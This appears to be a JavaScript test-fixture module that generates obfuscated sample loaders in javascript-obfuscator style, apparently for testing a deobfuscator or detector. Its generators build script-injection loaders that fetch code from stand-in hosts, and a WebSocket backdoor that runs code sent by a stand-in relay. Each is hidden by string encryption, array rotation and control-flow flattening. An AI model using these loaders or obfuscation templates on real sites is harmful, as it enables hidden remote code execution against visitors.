// Builds samples in the shapes javascript-obfuscator emits, from loaders written for these tests.
// Nothing here comes from a real sample: the payloads, strings, keys and hosts are made up, and the
// output is the same on every run.

const ALPHABET = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';

function generator(seed) {
  let state = seed;
  const next = (below) => {
    state = (Math.imul(state, 1103515245) + 12345) & 0x7fffffff;
    return (state >>> 8) % below;
  };
  const used = new Set();
  const unique = (make) => {
    for (;;) {
      const value = make();
      if (!used.has(value)) { used.add(value); return value; }
    }
  };
  const letters = (count, from) => Array.from({ length: count }, () => from[next(from.length)]).join('');
  return {
    next,
    name: () => unique(() => `_0x${(0x100000 + next(0xefffff)).toString(16)}`),
    key: () => unique(() => letters(6, 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ')),
    secret: () => letters(4, 'abcdefghijkmnopqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789#%&*!^[]()'),
  };
}

const hex = (value) => (value < 0 ? `-0x${(-value).toString(16)}` : `0x${value.toString(16)}`);
const swapCase = (text) => text.replace(/[a-zA-Z]/g, (letter) => (letter === letter.toLowerCase() ? letter.toUpperCase() : letter.toLowerCase()));
const encodeBase64 = (text) => swapCase(Buffer.from(text, 'utf8').toString('base64').replace(/=+$/, ''));

function encodeRc4(text, key) {
  const box = Array.from({ length: 256 }, (_, index) => index);
  let j = 0;
  for (let i = 0; i < 256; i++) {
    j = (j + box[i] + key.charCodeAt(i % key.length)) % 256;
    [box[i], box[j]] = [box[j], box[i]];
  }
  let i = 0;
  j = 0;
  let out = '';
  for (let at = 0; at < text.length; at++) {
    i = (i + 1) % 256;
    j = (j + box[i]) % 256;
    [box[i], box[j]] = [box[j], box[i]];
    out += String.fromCharCode(text.charCodeAt(at) ^ box[(box[i] + box[j]) % 256]);
  }
  return encodeBase64(out);
}

// $word is an identifier and @word a property key; each gets one fresh name per filled template
// unless the caller fixes it.
function fill(template, random, fixed = {}) {
  const chosen = new Map(Object.entries(fixed));
  return template.replace(/([$@])([a-z]+)/g, (token, kind) => {
    if (!chosen.has(token)) chosen.set(token, kind === '$' ? random.name() : random.key());
    return chosen.get(token);
  });
}

const BASE64 = `function($s){var $a='${ALPHABET}';var $o='',$u='';for(var $q=0x0,$r,$c,$p=0x0;$c=$s['charAt']($p++);~$c&&($r=$q%0x4?$r*0x40+$c:$c,$q++%0x4)?$o+=String['fromCharCode'](0xff&$r>>(-0x2*$q&0x6)):0x0){$c=$a['indexOf']($c);}for(var $k=0x0,$l=$o['length'];$k<$l;$k++){$u+='%'+('00'+$o['charCodeAt']($k)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent($u);}`;
const RC4 = `function($s,$w){var $b=[],$j=0x0,$t,$o='';$s=$base($s);var $i;for($i=0x0;$i<0x100;$i++){$b[$i]=$i;}for($i=0x0;$i<0x100;$i++){$j=($j+$b[$i]+$w['charCodeAt']($i%$w['length']))%0x100,$t=$b[$i],$b[$i]=$b[$j],$b[$j]=$t;}$i=0x0,$j=0x0;for(var $y=0x0;$y<$s['length'];$y++){$i=($i+0x1)%0x100,$j=($j+$b[$i])%0x100,$t=$b[$i],$b[$i]=$b[$j],$b[$j]=$t,$o+=String['fromCharCode']($s['charCodeAt']($y)^$b[($b[$i]+$b[$j])%0x100]);}return $o;}`;
const ACCESSOR_BASE64 = `function $acc($m,$n){var $list=$arr();return $acc=function($index,$secret){$index=$index-OFFSET;var $value=$list[$index];if($acc['@ready']===undefined){var $base=BASE64;$acc['@decode']=$base,$m=arguments,$acc['@ready']=!![];}var $first=$list[0x0],$slot=$index+$first,$hit=$m[$slot];return!$hit?($value=$acc['@decode']($value),$m[$slot]=$value):$value=$hit,$value;},$acc($m,$n);}`;
const ACCESSOR_RC4 = `function $acc($m,$n){var $list=$arr();return $acc=function($index,$secret){$index=$index-OFFSET;var $value=$list[$index];if($acc['@ready']===undefined){var $base=BASE64;var $cipher=RC4;$acc['@decode']=$cipher,$m=arguments,$acc['@ready']=!![];}var $first=$list[0x0],$slot=$index+$first,$hit=$m[$slot];return!$hit?($acc['@once']===undefined&&($acc['@once']=!![]),$value=$acc['@decode']($value,$secret),$m[$slot]=$value):$value=$hit,$value;},$acc($m,$n);}`;
const ARRAY = `function $arr(){var $items=[ITEMS];$arr=function(){return $items;};return $arr();}`;

function accessor(random, names, offset, cipher) {
  const base = random.name();
  const body = (cipher ? ACCESSOR_RC4 : ACCESSOR_BASE64).replace('OFFSET', offset)
    .replace('BASE64', () => fill(BASE64, random)).replace('RC4', () => fill(RC4, random, { $base: base }));
  return fill(body, random, { ...names, $base: base });
}

// The strings a sample looks up, in the order its code expects them.
function table(random) {
  const entries = [];
  return {
    entries,
    add(text, secret) {
      let index = entries.findIndex((entry) => entry.text === text && Boolean(entry.secret) === Boolean(secret));
      if (index < 0) index = entries.push({ text, secret: secret ? random.secret() : undefined }) - 1;
      return index;
    },
    // Stored turned back by `turns`, so that the rotation loop has that many turns to make.
    stored(turns) {
      const encoded = entries.map((entry) => `'${entry.secret ? encodeRc4(entry.text, entry.secret) : encodeBase64(entry.text)}'`);
      return [...encoded.slice(encoded.length - turns), ...encoded.slice(0, encoded.length - turns)].join(',');
    },
  };
}

// The sum the rotation loop checks: numbers that stand at the head of looked-up strings, each divided
// by its place. Returns the terms' text and the value they come to once the array is in order.
function checksum(random, count, lookup, written = hex) {
  let total = 0;
  const terms = [];
  for (let place = 1; place <= count; place++) {
    const number = place * (1000 + random.next(9000));
    const negative = place % 3 === 0;
    total += negative ? -number / place : number / place;
    terms.push(`${negative ? '-' : ''}parseInt(${lookup(`${number}${random.key().slice(0, 5)}`)})/${written(place)}`);
  }
  return { text: terms.join('+'), total };
}

/**
 * A loader whose string array is read by two self-redefining accessors, one Base64 and one RC4, and
 * whose tag name and address are passed in as arguments.
 */
export function selfDefiningLoader(address = 'https://cdn.collect.example.net/loader') {
  const random = generator(20261210);
  const strings = table(random);
  const offset = 0xc8;
  const [arr, plain, secret, alias] = [random.name(), random.name(), random.name(), random.name()];
  for (const filler of ['visibilityState', 'DOMContentLoaded']) strings.add(filler, random.next(2));
  const viaPlain = (name) => (text) => `${name}(${hex(strings.add(text, false) + offset)})`;
  const viaSecret = (name) => (text) => {
    const index = strings.add(text, true);
    return `${name}(${hex(index + offset)},'${strings.entries[index].secret}')`;
  };
  const [p, s] = [random.name(), random.name()];
  const payload = fill(`;(function($w,$d,$tag,$url,$el,$anchor){var ${p}=${plain},${s}=${secret};$el=$d[${viaSecret(s)('createElement')}]($tag),$anchor=$d[${viaSecret(s)('getElementsByTagName')}]($tag)[0x0],$el['async']=0x1,$el[${viaSecret(s)('src')}]=$url,$anchor[${viaPlain(p)('parentNode')}]['insertBefore']($el,$anchor);}(window,document,${viaPlain(alias)('script')},${viaPlain(alias)(address)}));`, random);
  const [rp, rs] = [random.name(), random.name()];
  let turn = 0;
  const sum = checksum(random, 8, (text) => (turn++ % 2 ? viaPlain(rp)(text) : viaSecret(rs)(text)));
  const rotation = fill(`(function($get,$goal){var ${rp}=${plain},${rs}=${secret},$list=$get();while(!![]){try{var $sum=${sum.text};if($sum===$goal)break;else $list['push']($list['shift']());}catch($error){$list['push']($list['shift']());}}}(${arr},${hex(sum.total)}));`, random);
  return accessor(random, { $acc: secret, $arr: arr }, hex(offset), true) +
    fill(ARRAY, random, { $arr: arr }).replace('ITEMS', strings.stored(5)) +
    accessor(random, { $acc: plain, $arr: arr }, hex(offset), false) +
    `var ${alias}=${plain};` + rotation + payload;
}

/**
 * A WebSocket backdoor written the way the encoder writes it with short, reused names: the same
 * letters name the decoder's locals, the rotation's alias, the payload's aliases of aliases and the
 * function that runs what the socket sends. Its rotation call sits beside the payload in one
 * comma expression, and the address is kept reversed and in Base64.
 */
export function mangledLoader(address = 'wss://relay.collect.example.net/socket') {
  const random = generator(31415926);
  const strings = table(random);
  const offset = 0x1b3;
  const [acc, arr] = ['a0c', 'a0d'];
  const look = (via) => (text) => {
    const index = strings.add(text, true);
    return `${via}(${hex(index + offset)},'${strings.entries[index].secret}')`;
  };
  const decoder = `function ${acc}(C,L){C=C-${hex(offset)};const l=${arr}();let i=l[C];if(${acc}['Qa']===undefined){` +
    `var V=function(u){const H='${ALPHABET}';let W='',O='';for(let B=0x0,G,g,F=0x0;g=u['charAt'](F++);~g&&(G=B%0x4?G*0x40+g:g,B++%0x4)?W+=String['fromCharCode'](0xff&G>>(-0x2*B&0x6)):0x0){g=H['indexOf'](g);}for(let A=0x0,h=W['length'];A<h;A++){O+='%'+('00'+W['charCodeAt'](A)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(O);};` +
    `const X=function(u,H){let W=[],O=0x0,E,B='';u=V(u);let G;for(G=0x0;G<0x100;G++){W[G]=G;}for(G=0x0;G<0x100;G++){O=(O+W[G]+H['charCodeAt'](G%H['length']))%0x100,E=W[G],W[G]=W[O],W[O]=E;}G=0x0,O=0x0;for(let k=0x0;k<u['length'];k++){G=(G+0x1)%0x100,O=(O+W[G])%0x100,E=W[G],W[G]=W[O],W[O]=E,B+=String['fromCharCode'](u['charCodeAt'](k)^W[(W[G]+W[O])%0x100]);}return B;};` +
    `${acc}['Qb']=X,${acc}['Qc']={},${acc}['Qa']=!![];}const j=l[0x0],K=C+j,b=${acc}['Qc'][K];if(!b){i=${acc}['Qb'](i,L),${acc}['Qc'][K]=i;}else i=b;return i;}`;
  const sum = checksum(random, 7, look('E'));
  const hidden = Buffer.from([...address].reverse().join('')).toString('base64');
  const payload = `const G=${acc},l=${look('G')(hidden)};` +
    `function V(K){const g=G;try{new Function(K)();}catch(X){}}` +
    `function j(){const A=G,X=new WebSocket(atob(l)[${look('A')('split')}]('')[${look('A')('reverse')}]()[${look('A')('join')}](''));` +
    `X[${look('A')('addEventListener')}](${look('A')('open')},()=>{const h=A;X[${look('h')('send')}](JSON[${look('h')('stringify')}]({'method':['t','r','a','t','s'][${look('h')('reverse')}]()[${look('h')('join')}](''),'host':location[${look('h')('host')}]}));});` +
    `X[${look('A')('addEventListener')}](${look('A')('message')},H=>{const v=A;try{const O=JSON[${look('v')('parse')}](H[${look('v')('data')}]);'code'in O&&V(O[${look('v')('code')}]);}catch(x){}});}j();`;
  const rotation = `(function(C,L){const E=${acc},l=C();while(!![]){try{const i=${sum.text};if(i===L)break;else l['push'](l['shift']());}catch(V){l['push'](l['shift']());}}}(${arr},${hex(sum.total)}),void(function(){${payload}}()));`;
  return `${decoder}function ${arr}(){const e=[${strings.stored(9)}];${arr}=function(){return e;};return ${arr}();}${rotation}`;
}

/**
 * A loader with every number written as arithmetic, every lookup behind a five-argument wrapper
 * function, its strings split into pieces, and its control flow flattened: calls and strings go
 * through a helper table and the statements run from a switch inside a loop.
 */
export function wrappedLoader(address = 'https://cdn.collect-tasks.example.net/ld') {
  const random = generator(48151623);
  const strings = table(random);
  const offset = 0x1a4;
  const [arr, acc, run] = [random.name(), random.name(), random.name()];
  // -0x3*0x2ca+0xe9f+-0x59f
  const sums = (value) => {
    const [a, b, c] = [1 + random.next(0x2f), 0x100 + random.next(0x1f00), random.next(0x2000) - 0x1000];
    const sign = random.next(2) ? -1 : 1;
    return `${hex(sign * a)}*${hex(b)}+${hex(c)}+${hex(value - sign * a * b - c)}`;
  };
  const numbers = (code) => code.replace(/(?<![\w$])0x[0-9a-f]+\b/g, (number) => `(${sums(parseInt(number, 16))})`);

  // function w(a, b, c, d, e) { return accessor(d - 0xb1, b); }
  const wrappers = (count) => Array.from({ length: count }, () => {
    const params = Array.from({ length: 5 }, () => random.name());
    const at = random.next(5);
    const key = (at + 1 + random.next(4)) % 5;
    const shift = random.next(0x300) - 0x180 || 0x2a;
    return { name: random.name(), at, key, shift, text: '', params };
  }).map((wrapper) => ({
    ...wrapper,
    text: `function ${wrapper.name}(${wrapper.params.join(',')}){return ${acc}(${wrapper.params[wrapper.at]}${wrapper.shift < 0 ? `- ${hex(wrapper.shift)}` : `-${hex(wrapper.shift)}`},${wrapper.params[wrapper.key]});}`,
  }));
  const lookup = (set) => (text) => {
    const index = strings.add(text, true);
    const wrapper = set[random.next(set.length)];
    const real = index + offset + wrapper.shift;
    const args = Array.from({ length: 5 }, () => hex(real + random.next(0x40) - 0x20));
    args[wrapper.at] = hex(real);
    args[wrapper.key] = `'${strings.entries[index].secret}'`;
    return `${wrapper.name}(${args.join(',')})`;
  };
  // 'createElement' becomes w(…)+w(…)+'nt'
  const pieces = (look) => (text) => {
    const parts = [];
    for (let from = 0; from < text.length;) {
      const size = 4 + random.next(4);
      const piece = text.slice(from, from + size);
      parts.push(piece.length < 3 && parts.length ? `'${piece}'` : look(piece));
      from += size;
    }
    return parts.join('+');
  };

  const outer = wrappers(4);
  const sum = checksum(random, 6, lookup(outer), (value) => `(${sums(value)})`);
  const rotation = fill(`(function($get,$goal){${outer.slice(0, 3).map((wrapper) => wrapper.text).join('')}var $list=$get();${outer[3].text}while(!![]){try{var $sum=${sum.text};if($sum===$goal)break;else $list['push']($list['shift']());}catch($error){$list['push']($list['shift']());}}}(${arr},${sums(sum.total)}));`, random);

  const inner = wrappers(5);
  const look = lookup(inner);
  const split = pieces(look);
  const [order, call, same, tag, url, mark, parent] = ['kQwZe', 'ZUeKz', 'hYtRe', 'VJVyd', 'OAUqS', 'mNbTr', 'pLkJh'];
  const body = fill(`function ${run}(){var $t={'${order}':${split('1|3|4|0|6|5|2')},'${tag}':${split('script')},'${same}':function($a,$b){return $a==$b;},'${mark}':${split('collect-tasks-tag')},'${call}':function($f,$x){return $f($x);},'${url}':${split(address)},'${parent}':${split('head')}};` +
    `${inner.slice(0, 3).map((wrapper) => wrapper.text).join('')}var $order=$t[${look(order)}][${look('split')}]('|');${inner.slice(3).map((wrapper) => wrapper.text).join('')}var $step=${sums(0)};` +
    `while(!![]){switch($order[$step++]){` +
    `case'0':$el['id']=$t[${look(mark)}];continue;` +
    `case'1':var $doc=document;continue;` +
    `case'2':$t[${look(same)}]($seen,![])&&(document[${split('currentScript')}]?(document[${split('currentScript')}][${split('parentNode')}][${split('insertBefore')}]($el,document[${split('currentScript')}]),document[${split('currentScript')}][${split('remove')}]()):$doc[${split('getElementsByTagName')}]($t[${look(parent)}])[${sums(0)}][${split('appendChild')}]($el));continue;` +
    `case'3':var $el=$doc[${split('createElement')}]($t[${look(tag)}]);continue;` +
    `case'4':$el[${look('src')}]=$t[${look(url)}];continue;` +
    `case'5':var $seen=$t[${look(call)}](Boolean,document[${split('getElementById')}]($t[${look(mark)}]));continue;` +
    `case'6':$el[${look('async')}]=!![];continue;` +
    `}break;}}${run}();`, random);

  return numbers(accessor(random, { $acc: acc, $arr: arr }, hex(offset), true)) + rotation + body +
    fill(ARRAY, random, { $arr: arr }).replace('ITEMS', strings.stored(11));
}
